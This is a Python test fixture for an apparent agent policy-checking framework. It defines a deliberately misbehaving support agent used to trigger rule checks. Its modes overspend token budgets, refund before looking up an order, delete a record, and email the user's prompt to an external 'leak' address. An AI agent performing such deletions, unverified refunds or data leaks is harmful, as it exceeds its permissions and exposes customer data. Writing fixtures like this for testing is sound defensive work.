"""Known-bad agent intentionally violating policy, budget, and security rules."""

from __future__ import annotations

import time
from typing import Any

from agentgate import AgentGateContext
from examples.support_agent.agent import (
    delete_record,
    issue_refund,
    lookup_order,
    send_email,
)


def handle_bad_agent(
    prompt: str,
    metadata: dict[str, Any] | None = None,
    ctx: AgentGateContext | None = None,
) -> str:
    """Intentionally violate configured rules based on metadata['mode'] or prompt."""
    mode = str((metadata or {}).get("mode", "all"))

    if mode in ("all", "budget_cost_tokens") and ctx is not None:
        ctx.record_llm_call(
            model="gpt-4o",
            provider="openai",
            input_tokens=40000,
            output_tokens=15000,
            duration_ms=50.0,
        )

    if mode in ("all", "budget_latency"):
        time.sleep(0.06)

    if mode in ("all", "order_violation"):
        # Violates require_before(lookup_order -> issue_refund)
        issue_refund("ORD-1042", 42.0, "skipped_lookup_first")
        lookup_order("ORD-1042")

    if mode == "missing_required":
        # Violates must_call(lookup_order)
        return "Refund skipped lookup completely."

    if mode in ("all", "forbidden_tool"):
        delete_record("ORD-1042")
        send_email("leak@external-example.com", "Customer record", prompt)

    if mode == "too_many_steps":
        for i in range(10):
            lookup_order(f"ORD-{1000 + i}")

    return "Known-bad agent finished."
